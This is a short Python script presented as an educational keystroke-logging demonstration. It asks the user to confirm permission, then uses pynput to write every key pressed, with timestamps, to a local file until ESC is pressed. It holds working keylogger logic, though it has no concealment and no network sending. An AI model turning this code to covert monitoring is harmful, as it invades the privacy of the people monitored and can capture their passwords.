# Keystroke Logging Demonstration
# Educational Purpose Only

from pynput import keyboard
from datetime import datetime
import sys

LOG_FILE = "keystrokes.log"

print("=" * 45)
print("      KEYSTROKE LOGGING DEMONSTRATION")
print("=" * 45)
print("AGREEMENT:")
print("This program is strictly for educational use.")
print("I confirm that I have permission to run this")
print("program on this system.")
print("Unauthorized monitoring is illegal.\n")

agreement = input("Do you agree to the above statement? (yes/no): ").strip().lower()

if agreement != "yes":
    print("Agreement not accepted. Program terminated.")
    sys.exit()

print("\nLogging started...")
print("Press ESC to stop the program.\n")

def on_press(key):
    with open(LOG_FILE, "a") as file:
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        try:
            file.write(f"[{timestamp}] {key.char}\n")
        except AttributeError:
            file.write(f"[{timestamp}] {key}\n")

def on_release(key):
    if key == keyboard.Key.esc:
        print("\nESC pressed. Logging stopped.")
        print("Please open 'keystrokes.log' to see output.")
        input("Press ENTER to exit...")
        return False

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()

sys.exit()